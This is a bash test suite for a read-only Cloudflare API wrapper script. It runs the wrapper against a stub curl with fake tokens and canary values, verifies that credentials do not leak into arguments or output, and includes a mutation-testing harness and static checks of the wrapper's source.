#!/usr/bin/env bash
# Hermetic suite for plugins/soleur/scripts/cloudflare-readonly.sh (#10479, Class R wrapper).
#
# NO network, NO Doppler, NO real credential. The wrapper calls /usr/bin/curl by absolute path,
# so the suite runs a COPY of it in which exactly one line (`CURL=/usr/bin/curl`) is rewritten
# to a stub, with an exactly-one-match assertion. The curl child gets an EMPTY environment
# (`env -i`), so the stub reads its scenario (status, body, exit, stderr canary) from fixture
# files next to itself and logs argv (NUL-separated), stdin and its own exported environment to
# files next to itself. Real jq. Fake distinctive tokens.
#
# MUTATION HARNESS. `mutate` copies the wrapper, applies ONE literal edit (exactly-one-match,
# `bash -n` clean, differs from the original), re-runs THIS suite in a child (recursion guard:
# CF_RO_TEST_INNER) restricted to the relevant row groups, and counts the row as caught only
# when the child fails WITH THE NAMED ROW. Controls: the pristine copy and a benign comment edit
# both pass, so the suite does not red on every edit; a stub whose log is blind reds the wire
# floor, so a vacuous recorder cannot pass.
#
# Scratch lives under the worktree (Class R item 6: no write outside the worktree) and is removed
# on exit. Tokens reach the wrapper through `env -i NAME=value ...` argument lists, never through
# a helper function's prefix assignment.
set -uo pipefail

TESTDIR="$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd)"
# A suite-mutation child runs a COPY of this file from scratch; it names the real test dir here (inner children only).
if [[ -n "${CF_RO_TEST_INNER:-}" && -n "${CF_RO_TESTDIR:-}" ]]; then TESTDIR="$CF_RO_TESTDIR"; fi
REPO_ROOT="$(cd "$TESTDIR/../../.." && pwd)"
SELF="$TESTDIR/$(basename "${BASH_SOURCE[0]}")"
PROD="$TESTDIR/../scripts/cloudflare-readonly.sh"

# Owning trap BEFORE the helper is sourced (test-helpers.sh composes its incident-sandbox cleanup over an
# existing EXIT trap; one installed afterwards would replace it and leak the sandbox).
WORK=""
cleanup() {
  if [[ -n "${WORK:-}" ]]; then rm -rf -- "${WORK:?}"; fi
}
trap cleanup EXIT
# shellcheck source=plugins/soleur/test/test-helpers.sh
source "$TESTDIR/test-helpers.sh" || { echo "FATAL: could not source test-helpers.sh" >&2; exit 2; }
# test-helpers.sh runs `set -euo pipefail`; this suite accumulates failures instead.
set +e -uo pipefail
assert_fixture_dir "$REPO_ROOT"

INNER="${CF_RO_TEST_INNER:-}"
SELECT="${CF_RO_GROUPS:-all}"
SUT_SRC="$PROD"
if [[ -n "$INNER" && -n "${CF_RO_SUT:-}" ]]; then SUT_SRC="$CF_RO_SUT"; fi

pass=0
fail=0
asserted=0
ok() { pass=$((pass + 1)); printf 'ok   - %s\n' "$1"; }
no() { fail=$((fail + 1)); printf 'FAIL - %s\n' "$1"; }
# t <label> <command...>: passes when the command returns 0. `asserted` moves at the call site.
t() {
  local label="$1"
  shift
  asserted=$((asserted + 1))
  if "$@"; then ok "$label"; else no "$label"; fi
}
# tn <label> <command...>: passes when the command returns NON-zero.
tn() {
  local label="$1"
  shift
  asserted=$((asserted + 1))
  if "$@"; then no "$label"; else ok "$label"; fi
}
vok() { asserted=$((asserted + 1)); ok "$1"; }
vno() { asserted=$((asserted + 1)); no "$1"; }
# A group can be selected whole (`proj`) or by part (`proj:colo`). A mutant names the parts that hold every row it breaks; a part
# that does not exist runs nothing, so its mutant is reported as not caught.
want() { [[ "$SELECT" == all || ",$SELECT," == *",$1,"* || ",$SELECT," == *",$1:"* ]]; }
part() { [[ "$SELECT" == all || ",$SELECT," == *",$1,"* || ",$SELECT," == *",$1:$2,"* ]]; } # part <group> <part>
whole() { [[ "$SELECT" == all || ",$SELECT," == *",$1,"* ]]; } # whole <group>: every part of it is selected

# --- RED: the wrapper must exist. A missing file is a clean failure, not an error. ---
if [[ ! -f "$SUT_SRC" ]]; then
  vno "wrapper present: $SUT_SRC does not exist (RED until the wrapper is written)"
  printf '\n%s passed, %s failed\n' "$pass" "$fail"
  exit 1
fi

# --- scratch (in-worktree), owned trap ---
WORK="$(mktemp -d "$REPO_ROOT/.cf-readonly-test.XXXXXXXX")" || { echo "FATAL: mktemp failed" >&2; exit 2; }
assert_fixture_dir "$WORK"
case "$WORK" in "$REPO_ROOT"/.cf-readonly-test.?*) : ;; *) echo "FATAL: unexpected scratch path" >&2; exit 2 ;; esac
export TMPDIR="$WORK"
trap 'cleanup; trap - INT; kill -INT $$' INT
trap 'cleanup; trap - TERM; kill -TERM $$' TERM
trap 'cleanup; trap - HUP; kill -HUP $$' HUP

STUB="$WORK/stub"
assert_fixture_dir "$STUB"
mkdir -p "$STUB" || { echo "FATAL: mkdir failed" >&2; exit 2; }

# --- fake credentials (synthesized; punctuation-complete so the stdin channel is proven intact) ---
TOK_Z="zfake""ZONESET.Ab~1+2/3=x-9"
TOK_R="rfake""RULESET.Cd~4+5/6=y-8"
TOK_A="afake""AUDITTK.Ef~7+8/9=z-7"
TOK_P="pfake""PAGERUL.Ij~2+3/4=v-5"
TOK_N="nfake""ANALYTIC.Kl~6+7/8=u-4"
TOK_N_PLAIN="nfake""ANALYTICplain9"
TOK_T="tfake""TUNNELR.Mn~8+9/0=t-3"
TOK_BARE="bfake""BARE.Gh~0+1/2=w-6"
CANARY_BODY="CANARYBODY_7f3a91"
CANARY_ERR="CANARYERR_91bcd2"
ZONE="0123456789abcdef0123456789abcdef"
ACCT="fedcba9876543210fedcba9876543210"
TUNNEL="11111111-2222-3333-4444-555555abcdef"
ZONE_ALT="aaaaaaaabbbbbbbbccccccccdddddddd"
BASE_URL="https://api.cloudflare.com/client/v4"
HOMEDIR="$WORK/home"
assert_fixture_dir "$HOMEDIR"
mkdir -p "$HOMEDIR" || { echo "FATAL: mkdir failed" >&2; exit 2; }
BASE_ENV=(
  "HOME=$HOMEDIR" "DOPPLER_PROJECT=soleur" "DOPPLER_CONFIG=prd_terraform"
  "CF_ZONE_ID=$ZONE" "CF_ACCOUNT_ID=$ACCT" "CF_TUNNEL_ID=$TUNNEL"
  "CF_API_TOKEN_ZONE_SETTINGS=$TOK_Z" "CF_API_TOKEN_RULESETS=$TOK_R" "CF_API_TOKEN_PAGERULES_READ=$TOK_P" "CF_API_TOKEN_AUDIT=$TOK_A"
  "CF_API_TOKEN_ANALYTICS_READ=$TOK_N" "CF_API_TOKEN_TUNNEL_READ=$TOK_T"
)
LEAK_NEEDLES=("$TOK_Z" "$TOK_R" "$TOK_P" "$TOK_A" "$TOK_N" "$TOK_T" "$TOK_BARE" "$CANARY_BODY" "$CANARY_ERR"
  "EXPR_CANARY" "DESC_CANARY" "ACTOR_CANARY" "203.0.113.77" "198.51.100.1" "PATTERN_CANARY" "Bearer")
SUBS=(ssl-mode config-entrypoint pagerules-ssl change-history tunnel-connections)
ANSUBS=(analytics-health analytics-edge-errors)
# the per-colo read takes two integers (hours and an end offset), so it is kept out of ANSUBS, whose loops pass one
COLOSUBS=(analytics-health-colo)
ALLSUBS=("${SUBS[@]}" "${ANSUBS[@]}" "${COLOSUBS[@]}")
# census counts derived from the expected-name arrays (never a literal): dispatcher arms (one per name plus the refusing
# default) and cf_graphql callers (one per analytics name)
NARMS=$((${#ALLSUBS[@]} + 1))
NGQL=$((${#ANSUBS[@]} + ${#COLOSUBS[@]}))
GQL_URL="$BASE_URL/graphql"
HOURS_DEFAULT=24
OFFSET_DEFAULT=48
# sargs <subcommand>: SARGS is the argument vector for a subcommand (the analytics ones take an hours argument, the per-colo
# read an end offset as well).
SARGS=()
sargs() {
  SARGS=("$1")
  case "$1" in
    analytics-health | analytics-edge-errors) SARGS+=("$HOURS_DEFAULT") ;;
    analytics-health-colo) SARGS+=("$HOURS_DEFAULT" "$OFFSET_DEFAULT") ;;
  esac
}

# --- the stub curl (path rewritten into the sandbox copy of the wrapper) ---
assert_fixture_dir "$STUB"
cat > "$STUB/curl" <<'STUB_EOF'
#!/bin/bash
# Records argv FIRST (NUL-separated), then validates it against the CLOSED set of flags the wrapper is modeled to
# send. Anything else is logged to refusal.log and refused with exit 64. stdin is read and logged ONLY when the
# argv carries `--config -`.
D="${0%/*}"
printf "called\n" >> "$D/calls.log"
ARGLOG="$D/argv.bin"
for a in "$@"; do printf "%s\0" "$a" >> "$ARGLOG"; done
refuse() { printf "%s\n" "$1" >> "$D/refusal.log"; exit 64; }
args=("$@"); n=$#; i=0; cfg=0; method=""
GQL="https://api.cloudflare.com/client/v4/graphql"
url=""; if ((n > 0)); then url="${args[$((n - 1))]}"; fi
while ((i < n)); do
  a="${args[$i]}"
  case "$a" in
    --disable | -sS) : ;;
    --noproxy) i=$((i + 1)); [[ "${args[$i]-}" == '*' ]] || refuse "noproxy-arg" ;;
    -X) i=$((i + 1)); method="${args[$i]-}"
        case "$method" in
          GET) [[ "$url" != "$GQL" ]] || refuse "-X-GET-for-graphql" ;;
          POST) [[ "$url" == "$GQL" ]] || refuse "-X-POST-not-graphql" ;;
          *) refuse "-X-arg" ;;
        esac ;;
    --max-time) i=$((i + 1)); [[ "${args[$i]-}" =~ ^[0-9]+$ ]] || refuse "max-time-arg" ;;
    --max-redirs) i=$((i + 1)); [[ "${args[$i]-}" == 0 ]] || refuse "max-redirs-arg" ;;
    -w) i=$((i + 1)); [[ "${args[$i]-}" == $'\n%{http_code}' ]] || refuse "-w-arg" ;;
    --config) i=$((i + 1)); [[ "${args[$i]-}" == '-' ]] || refuse "config-arg"; cfg=1 ;;
    https://*) ((i == n - 1)) || refuse "url-not-last" ;;
    *) refuse "flag:$a" ;;
  esac
  i=$((i + 1))
done
if ((cfg == 1)); then
  while IFS= read -r l || [[ -n "$l" ]]; do printf "%s\n" "$l" >> "$D/stdin.log"; done
fi
if [[ "$method" == POST ]]; then
  # a POST carries exactly three config lines: one Authorization, one Content-Type, one data-raw
  # (counted over the whole log, so a second POST of one run is refused)
  sl=(); if [[ -f "$D/stdin.log" ]]; then mapfile -t sl < "$D/stdin.log"; fi
  nl=${#sl[@]} na=0 nc=0 nd=0
  for l in ${sl[@]+"${sl[@]}"}; do
    case "$l" in
      'header = "Authorization: Bearer '*) na=$((na + 1)) ;;
      'header = "Content-Type: application/json"') nc=$((nc + 1)) ;;
      'data-raw = "'*) nd=$((nd + 1)) ;;
    esac
  done
  [[ "$nl/$na/$nc/$nd" == "3/1/1/1" ]] || refuse "post-stdin:$nl/$na/$nc/$nd"
fi
export -p > "$D/env.log"
# the wrapper's OWN process environment, NAMES only (never a value): the stub's parent is the wrapper's bash, and
# /proc/<pid>/environ is what that process was exec'd with (the closed-environment rows read it; no caller can set it)
if [[ -r "/proc/$PPID/environ" ]]; then
  mapfile -d '' -t pe < "/proc/$PPID/environ"
  for e in "${pe[@]}"; do printf "%s\n" "${e%%=*}"; done > "$D/penv.log"
fi
# builtin reads (no subshell); the fixture files hold no NUL, and a body is written without a trailing newline
IFS= read -r -d '' status < "$D/status"; IFS= read -r -d '' body < "$D/body"; IFS= read -r -d '' ce < "$D/curl_exit"
if [[ -s "$D/stderr" ]]; then printf "%s\n" "$(<"$D/stderr")" >&2; fi
if [[ "$ce" != 0 ]]; then exit "$ce"; fi
if [[ "$status" == NONE ]]; then exit 0; fi
printf "%s\n%s" "$body" "$status"
STUB_EOF
if [[ -n "$INNER" && -n "${CF_RO_STUB_BLIND:-}" ]]; then
  sed -i 's|^ARGLOG=.*|ARGLOG=/dev/null|' "$STUB/curl"
fi
chmod +x "$STUB/curl"

SUTC="$WORK/cf.sh"
# Sandbox copy: exactly one line is rewritten. Returns non-zero (and says why) otherwise.
make_sandbox() { # $1 source, $2 destination
  local src="$1" dst="$2" n
  assert_fixture_dir "$dst"
  n=$(grep -c '^CURL=/usr/bin/curl$' "$src")
  if [[ "$n" != 1 ]]; then return 1; fi
  sed "s|^CURL=/usr/bin/curl\$|CURL=$STUB/curl|" "$src" > "$dst"
  chmod +x "$dst"
  grep -qF "CURL=$STUB/curl" "$dst"
}
SANDBOX_OK=1
if ! make_sandbox "$SUT_SRC" "$SUTC"; then SANDBOX_OK=0; fi

# --- scenario plumbing ---
fixture() { # status body [curl_exit] [stderr-text]
  assert_fixture_dir "$STUB"
  printf '%s' "$1" > "$STUB/status"
  printf '%s' "$2" > "$STUB/body"
  printf '%s' "${3:-0}" > "$STUB/curl_exit"
  printf '%s' "${4:-}" > "$STUB/stderr"
  # only the logs the last request left behind: a refused run leaves none, and then there is nothing to remove
  local f
  local -a stale=()
  for f in calls.log argv.bin stdin.log env.log refusal.log penv.log; do if [[ -e "$STUB/$f" ]]; then stale+=("${STUB:?}/$f"); fi; done
  if ((${#stale[@]} > 0)); then rm -f "${stale[@]}"; fi
}
RUNFLAGS=()
OUT="" ERR="" RC=0 L1=""
run() { # run [NAME=value ...] -- args...
  assert_fixture_dir "$WORK"
  local -a ev=()
  while [[ $# -gt 0 && "$1" != "--" ]]; do ev+=("$1"); shift; done
  shift
  OUT=$(/usr/bin/env -i PATH=/usr/bin:/bin ${ev[@]+"${ev[@]}"} "$BASH" ${RUNFLAGS[@]+"${RUNFLAGS[@]}"} "${SUTX:-$SUTC}" "$@" 2>"$WORK/err.txt" </dev/null)
  RC=$?
  # read without a subshell; a NUL would end the read early (status 0), and then the substitution reads the file as before
  if IFS= read -r -d '' ERR < "$WORK/err.txt"; then ERR=$(<"$WORK/err.txt"); fi
  while [[ "$ERR" == *$'\n' ]]; do ERR="${ERR%$'\n'}"; done
  { printf '%s\n' "$OUT"; printf '%s\n' "$ERR"; } > "$WORK/comb.txt"
  L1="${OUT%%$'\n'*}"
}
ENVX=()
mkenv() { # mkenv NAME... : BASE_ENV without the named variables
  ENVX=()
  local e n skip
  for e in "${BASE_ENV[@]}"; do
    skip=0
    for n in "$@"; do [[ "${e%%=*}" == "$n" ]] && skip=1; done
    if [[ "$skip" == 0 ]]; then ENVX+=("$e"); fi
  done
}
ncalls() {
  local -a l=()
  if [[ -f "$STUB/calls.log" ]]; then mapfile -t l < "$STUB/calls.log"; fi
  printf '%s' "${#l[@]}"
}
# calls_are <n>: curl was called exactly n times (ncalls without the subshell)
calls_are() {
  local -a l=()
  if [[ -f "$STUB/calls.log" ]]; then mapfile -t l < "$STUB/calls.log"; fi
  [[ "${#l[@]}" == "$1" ]]
}
ARGV=()
last_arg() {
  local n=${#ARGV[@]}
  if ((n > 0)); then printf '%s' "${ARGV[$((n - 1))]}"; fi
}
load_argv() {
  ARGV=()
  if [[ -f "$STUB/argv.bin" ]]; then mapfile -d '' -t ARGV < "$STUB/argv.bin"; fi
}
tok_of() { # bound token value per subcommand
  case "$1" in
    ssl-mode) printf '%s' "$TOK_Z" ;;
    config-entrypoint) printf '%s' "$TOK_R" ;;
    pagerules-ssl) printf '%s' "$TOK_P" ;;
    change-history) printf '%s' "$TOK_A" ;;
    tunnel-connections) printf '%s' "$TOK_T" ;;
    analytics-health | analytics-edge-errors | analytics-health-colo) printf '%s' "$TOK_N" ;;
  esac
}
tokvar_of() {
  case "$1" in
    ssl-mode) printf '%s' CF_API_TOKEN_ZONE_SETTINGS ;;
    config-entrypoint) printf '%s' CF_API_TOKEN_RULESETS ;;
    pagerules-ssl) printf '%s' CF_API_TOKEN_PAGERULES_READ ;;
    change-history) printf '%s' CF_API_TOKEN_AUDIT ;;
    tunnel-connections) printf '%s' CF_API_TOKEN_TUNNEL_READ ;;
    analytics-health | analytics-edge-errors | analytics-health-colo) printf '%s' CF_API_TOKEN_ANALYTICS_READ ;;
  esac
}
url_of() {
  case "$1" in
    ssl-mode) printf '%s' "$BASE_URL/zones/$ZONE/settings/ssl" ;;
    config-entrypoint) printf '%s' "$BASE_URL/zones/$ZONE/rulesets/phases/http_config_settings/entrypoint" ;;
    pagerules-ssl) printf '%s' "$BASE_URL/zones/$ZONE/pagerules?status=active" ;;
    tunnel-connections) printf '%s' "$BASE_URL/accounts/$ACCT/cfd_tunnel/$TUNNEL/connections" ;;
    analytics-health | analytics-edge-errors | analytics-health-colo) printf '%s' "$GQL_URL" ;;
  esac
}

# leak scan: 0 when the file is CLEAN, 1 when any needle is found (a literal substring test, never a pattern), 2 when it could not be
# scanned (an empty needle, an unreadable file). Every NUL-separated piece of the file is searched.
leak_scan() {
  local f="$1" n p
  local -a pieces=()
  for n in "${LEAK_NEEDLES[@]}"; do [[ -n "$n" ]] || return 2; done
  [[ -r "$f" ]] || return 2
  mapfile -d '' -t pieces < "$f"
  for p in ${pieces[@]+"${pieces[@]}"}; do
    for n in "${LEAK_NEEDLES[@]}"; do if [[ "$p" == *"$n"* ]]; then return 1; fi; done
  done
  return 0
}
has_file() { grep -qF -- "$2" "$1"; }
eq() { [[ "$1" == "$2" ]]; }
contains() { [[ "$1" == *"$2"* ]]; }
starts() { [[ "$1" == "$2"* ]]; }
matches() { [[ "$1" =~ $2 ]]; }
# argv_clean: no recorded curl argument holds a token of the six bound variables or an Authorization header
argv_clean() {
  local a n
  local -a ARGV=()
  load_argv
  for a in ${ARGV[@]+"${ARGV[@]}"}; do
    for n in "$TOK_Z" "$TOK_R" "$TOK_P" "$TOK_A" "$TOK_N" "$TOK_T" Authorization; do if [[ "$a" == *"$n"* ]]; then return 1; fi; done
  done
  return 0
}

# --- bodies ---
# jqm <jq arguments...>, jqm_in <stdin text> <jq arguments...>: jq for a FIXTURE body, remembered. The parent run records each
# (arguments, stdin) -> body pair, and a mutation child, which builds the same bodies, reads the record. The key is the whole input, so
# a changed fixture is built again; without a record jq runs. Never used on what the wrapper printed.
declare -A JQ_MEMO=()
# shellcheck source=/dev/null
if [[ -n "$INNER" && -r "${CF_RO_JQ_MEMO:-}" ]]; then source "$CF_RO_JQ_MEMO"; fi
jqm() { jqm_in "" "$@"; }
jqm_in() {
  local key out
  printf -v key '%s\x1f' "$@"
  if [[ -n "${JQ_MEMO[$key]+x}" ]]; then printf '%s\n' "${JQ_MEMO[$key]}"; return 0; fi
  out=$(jq "${@:2}" <<<"$1") || return
  if [[ -z "$INNER" ]]; then
    assert_fixture_dir "$WORK"
    printf 'JQ_MEMO[%q]=%q\n' "$key" "$out" >> "$WORK/jq_memo.sh"
  fi
  printf '%s\n' "$out"
}
SSL_OK='{"result":{"id":"ssl","value":"strict","editable":true,"modified_on":"2026-10-01T12:00:00.000000Z"},"success":true,"errors":[],"messages":[]}'
ENTRY_OK='{"success":true,"errors":[],"messages":[],"result":{"zz_extra":{"a":1},"rules":[{"id":"r1id","ref":"aaa111","version":"2","enabled":false,"action":"set_config","action_parameters":{"ssl":"strict"},"expression":"(http.host eq \"other.example\") EXPR_CANARY_1","description":"DESC_CANARY_1","last_updated":"2026-10-01T12:00:00Z"},{"ref":"dcb85b75bc3c4f4aa2a8c13a080bf854","enabled":true,"action":"set_config","action_parameters":{"ssl":"flexible"},"expression":"(http.host in {\"app.soleur.ai\" \"lb-staging.soleur.ai\"}) EXPR_CANARY_2","description":"DESC_CANARY_2","unknown_field":[1,2]},{"ref":"ccc333","enabled":true,"action":"set_config","action_parameters":{"ssl":"full"},"expression":"(http.host eq \"app.soleur.ai.evil\")"}],"description":"DESC_CANARY_TOP","name":"default","kind":"zone","phase":"http_config_settings","last_updated":"2026-10-01T12:00:00.000000Z","id":"entryid123","version":"7"}}'
PAGE_OK='{"success":true,"errors":[],"messages":[],"result":[{"id":"pr1","status":"active","priority":1,"targets":[{"target":"url","constraint":{"operator":"matches","value":"*app.soleur.ai/*PATTERN_CANARY"}}],"actions":[{"id":"always_use_https"},{"id":"ssl","value":"flexible"}]},{"id":"pr2","status":"active","priority":2,"targets":[{"target":"url","constraint":{"operator":"matches","value":"*other.example/*"}}],"actions":[{"id":"forwarding_url","value":{"url":"https://x.example","status_code":301}}]}]}'
TUNNEL_CID1="00000000-1111-2222-3333-444444abcdef"
TUNNEL_CID2="99999999-8888-7777-6666-555555fedcba"
TUNNEL_OK='{"success":true,"errors":[],"messages":[],"result":[{"id":"stale0","run_at":"2026-12-12T08:00:00Z","conns":[]},{"id":"EXPR_CANARY_conn","run_at":"2026-12-12T09:00:00Z","conns":[{"id":"c1","uuid":"c1","client_id":"00000000-1111-2222-3333-444444abcdef","client_version":"DESC_CANARY_cv","colo_name":"hel01","origin_ip":"203.0.113.77","opened_at":"2026-12-12T10:00:01Z","is_pending_reconnect":false},{"id":"c2","uuid":"c2","client_id":"00000000-1111-2222-3333-444444abcdef","colo_name":"ams01","origin_ip":"198.51.100.1","opened_at":"2026-12-12T10:00:00.5Z"},{"id":"c3","uuid":"c3","client_id":"00000000-1111-2222-3333-444444abcdef","colo_name":"hel01","origin_ip":"203.0.113.77","opened_at":"2026-12-12T10:00:00.25Z"},{"id":"c4","uuid":"c4","client_id":"00000000-1111-2222-3333-444444abcdef","colo_name":"hel01","origin_ip":null,"opened_at":"2026-12-12T10:00:02Z"}]}]}'
audit_body() { # $1 = number of rows
  jqm -nc --argjson n "$1" '{success:true,errors:[],messages:[],result:[range($n)|{id:("row"+tostring),action:{type:(if .%2==0 then "token_create" else "zone.ruleset_update" end),time:("2026-11-0"+((.%9+1)|tostring)+"T10:00:00Z"),result:true},actor:{email:"ACTOR_CANARY@example.com",ip:"203.0.113.77",type:"user"},resource:{type:"token",id:"x"}}],result_info:{count:($n|tostring),cursor:"c"}}'
}
ok_body() {
  case "$1" in
    ssl-mode) printf '%s' "$SSL_OK" ;;
    config-entrypoint) printf '%s' "$ENTRY_OK" ;;
    pagerules-ssl) printf '%s' "$PAGE_OK" ;;
    change-history) audit_body 3 ;;
    tunnel-connections) printf '%s' "$TUNNEL_OK" ;;
    analytics-health) gql_wrap "$HEALTH_OK_GROUPS" ;;
    analytics-edge-errors) gql_wrap "$EDGE_OK_GROUPS" ;;
    analytics-health-colo) gql_wrap "$COLO_OK_GROUPS" ;;
  esac
}
# GraphQL bodies: the groups array sits under data.viewer.zones[0].httpRequestsAdaptiveGroups
gql_wrap() { printf '{"data":{"viewer":{"zones":[{"httpRequestsAdaptiveGroups":%s}]}},"errors":null}' "$1"; }
HEALTH_OK_GROUPS='[{"count":120,"sum":{"visits":"EXPR_CANARY_sum"},"dimensions":{"datetimeHour":"2026-11-01T10:00:00Z","clientIP":"203.0.113.77"},"avg":{"originResponseDurationMs":332.456},"quantiles":{"originResponseDurationMsP50":300.04,"originResponseDurationMsP90":477.96}},{"count":80,"dimensions":{"datetimeHour":"2026-11-01T11:00:00Z"},"avg":{"originResponseDurationMs":null},"quantiles":{"originResponseDurationMsP50":null,"originResponseDurationMsP90":null}},{"count":7,"dimensions":{"datetimeHour":"2026-11-01T12:00:00Z"},"avg":{"originResponseDurationMs":0},"quantiles":{"originResponseDurationMsP50":269,"originResponseDurationMsP90":855}}]'
# per-colo groups: out of [hour, colo] order on purpose, canaries in unprojected positions, a null and a zero duration
COLO_OK_GROUPS='[{"count":40,"sum":{"visits":"EXPR_CANARY_csum"},"dimensions":{"datetimeHour":"2026-11-01T11:00:00Z","coloCode":"LHR","clientIP":"203.0.113.77"},"avg":{"originResponseDurationMs":512.34},"quantiles":{"originResponseDurationMsP50":480.06,"originResponseDurationMsP90":901.95}},{"count":12,"dimensions":{"datetimeHour":"2026-11-01T10:00:00Z","coloCode":"FRA"},"avg":{"originResponseDurationMs":null},"quantiles":{"originResponseDurationMsP50":null,"originResponseDurationMsP90":null}},{"count":9,"dimensions":{"datetimeHour":"2026-11-01T11:00:00Z","coloCode":"AMS"},"avg":{"originResponseDurationMs":0},"quantiles":{"originResponseDurationMsP50":300,"originResponseDurationMsP90":700}}]'
EDGE_OK_GROUPS='[{"count":4,"sum":{"visits":"DESC_CANARY_sum"},"dimensions":{"datetimeHour":"2026-11-01T12:00:00Z","edgeResponseStatus":520,"userAgent":"ACTOR_CANARY_ua"}},{"count":2,"dimensions":{"datetimeHour":"2026-11-01T11:00:00Z","edgeResponseStatus":502}},{"count":3,"dimensions":{"datetimeHour":"2026-11-01T11:00:00Z","edgeResponseStatus":503}},{"count":5,"dimensions":{"datetimeHour":"2026-11-01T10:00:00Z","edgeResponseStatus":502}}]'
ERR_BODY="{\"success\":false,\"errors\":[{\"code\":10000,\"message\":\"Authentication error $CANARY_BODY\"}],\"result\":null}"

EXERCISED=0
WIRE_ROWS=0
REFUSE_ROWS=0

# =============================================================================================
# Group: source (static guards on the wrapper file, each lacks-anchor paired with a has-anchor)
# =============================================================================================
STRIPPED="$WORK/stripped.sh"
assert_fixture_dir "$STRIPPED"
sed -E '/^[[:space:]]*#/d' "$SUT_SRC" > "$STRIPPED"
src_has() { grep -Eq -- "$1" "$STRIPPED"; }
count_sites() { grep -cF -- '"$CURL"' "$1"; }

# Subcommand set extraction (comments already stripped).
array_names() {
  local line
  line=$(grep -E '^SUBCOMMANDS=\(' "$1" | head -n 1)
  line="${line#SUBCOMMANDS=(}"
  line="${line%)}"
  printf '%s\n' $line
}
# Tolerant: any leading whitespace, optional single/double quotes, `a|b)` alternations; the default arm `*` is dropped.
LABEL_RE="^[[:space:]]*[\"']?[^[:space:]|)(;\"']+[\"']?([|][\"']?[^[:space:]|)(;\"']+[\"']?)*\\)"
dispatcher_block() {
  awk '/^[[:space:]]*case "\$SUB" in/{f=1;next} /^[[:space:]]*esac/{f=0} f' "$1"
}
case_labels() {
  dispatcher_block "$1" | grep -Eo "$LABEL_RE" | tr -d " \t)\"'" | tr '|' '\n' | grep -vx '\*'
}
case_arm_count() { # number of `;;` arm terminators inside the dispatcher block
  dispatcher_block "$1" | grep -o ';;' | wc -l
}
cf_graphql_sites() { grep -cE '(^|[^[:alnum:]_])cf_graphql[[:space:]]+[^[:space:]()]' "$1"; }
# every "$CURL" line must run behind an empty environment: count the lines that do NOT start the env -i form
curl_noenv_sites() { grep -F -- '"$CURL"' "$1" | grep -cvF -- '/usr/bin/env -i "$CURL" --disable' || true; }
cf_get_sites() { grep -cE '(^|[^[:alnum:]_])cf_get[[:space:]]+[^[:space:]()]' "$1"; }
cf_get_args() { grep -oE '(^|[^[:alnum:]_])cf_get[[:space:]]+"[^"]+"' "$1" | sed -E 's/^[^c]*cf_get[[:space:]]+//' | sort; }
curl_assigns() { grep -cE '(^|[^[:alnum:]_])CURL[[:space:]]*\+?=' "$1"; }
# jq / date census: every invocation line (outside the -x preflight tests) must run behind an empty environment.
# A TRAILING comment is not code: it can carry a decoy `$(/usr/bin/env -i /usr/bin/jq ` that would satisfy a presence census. The
# whitespace-before-# form leaves `$#`, `${x##y}` and `"$#"` alone.
strip_trailing() { sed -E 's/[[:space:]]+#.*$//' "$1"; }
# Every use of /usr/bin/jq or /usr/bin/date outside the `[ -x` preflight tests, and how many of them are the exact call form
# `$(/usr/bin/env -i /usr/bin/<tool> `. The two counts must be equal (and 10).
tool_uses() { grep -vE '\[ -x ' "$1" | grep -oE '/usr/bin/(jq|date)' | wc -l; }
tool_anchored() { grep -vE '\[ -x ' "$1" | grep -oE '[$][(]/usr/bin/env -i /usr/bin/(jq|date) ' | wc -l; }
# A tool path built from a variable: a /usr/bin directory stored in a variable, $VAR/jq, or an assignment whose value ends in /jq or /date.
VARPATH_RE='=[[:space:]]*["'"'"']?/usr/bin/?["'"'"']?([[:space:];]|$)|[$][{(]?[A-Za-z_][A-Za-z0-9_]*[})]?["'"'"']?/(jq|date)([^[:alnum:]_-]|$)|[$]\{[^}]*\}["'"'"']?/(jq|date)([^[:alnum:]_-]|$)|(^|[[:space:];])(local[[:space:]]+)?[A-Za-z_][A-Za-z0-9_]*=[^[:space:]]*/(jq|date)([^[:alnum:]_-]|$)'
varpath_hits() { grep -cE "$VARPATH_RE" "$1" || true; }
xtrace_names() { grep -oE '\$\{[A-Z_]+:\+x\}' "$1" | sed -E 's/^\$\{([A-Z_]+):\+x\}$/\1/' | sort -u; }
tokvar_names() { grep -oE 'TOKVAR=CF_[A-Z_]+' "$1" | sed 's/^TOKVAR=//' | sort -u; }
sorted_join() { printf '%s\n' "$@" | sort | tr '\n' ' '; }
# dollars_before_stdin <file of curl lines>: per line, how many `$` precede the ` < ` stdin feed (the argv part of the line)
dollars_before_stdin() { local cl; while IFS= read -r cl; do cl="${cl%% < *}"; printf '%s' "$cl" | tr -cd '$' | wc -c; done < "$1" | tr '\n' ' '; }
# fn_qlimit <function name>: the QLIMIT value that function assigns; tpl_limit <template constant>: the limit: in that template
fn_qlimit() { awk -v f="$1" '$0 ~ "^" f "\\(\\) \\{" {i=1; next} i && /^}/ {i=0} i' "$STRIPPED" | grep -oE '^[[:space:]]*QLIMIT=[0-9]+' | grep -oE '[0-9]+$'; }
tpl_limit() { grep -E "^$1=" "$STRIPPED" | grep -oE 'limit:[0-9]+' | head -n 1 | cut -d: -f2; }
# sub_calls <function name>: how many cf_graphql calls the body of that function holds
sub_calls() { awk -v f="$1" '$0 ~ "^" f "\\(\\) \\{" {i=1; next} i && /^}/ {i=0} i' "$STRIPPED" | grep -c 'cf_graphql '; }
MSG_RE_LINE="GQL_MSG_RE='^[A-Za-z0-9 ._'\"'\"'\"()-]{1,160}\$'"
# CTO ruling Q11 censuses. A pin proves an original line still exists; these catch an ADDITION in three syntax families only: a name
# read as $NAME or ${NAME, an identifier inside $(( )) or for (( )), and a ${NAME-/:-/=/?/+} expansion. They do NOT see ${!x}
# indirection, [[ -v NAME ]], declare -n, printf -v, read, bare (( )), let, array subscripts or a quote-split command word (the
# security fix round 1 found eight such one-line edits). The control for that class is the wrapper's closed environment: after
# the re-exec no unlisted name exists in the process's shell-visible environment, whatever the syntax (group `closed`, and its
# mutation rows). It does not close a file read or another process's environment (/proc/<pid>/environ); those are the code
# censuses' (redir_bad below, the source / . and tilde bans, the absolute-tool census). The censuses stay as tripwires. Each reads a file (the comment-stripped wrapper, or a control fixture) and prints a space-joined sorted list.
# name_set: every name read with $NAME or ${NAME (the prefix dropped), so a new ${X-default} read without a colon is still seen.
name_set() { grep -oE '[$][{]?[A-Za-z_][A-Za-z0-9_]*' "$1" | sed -E 's/^[$][{]?//' | sort -u | tr '\n' ' '; }
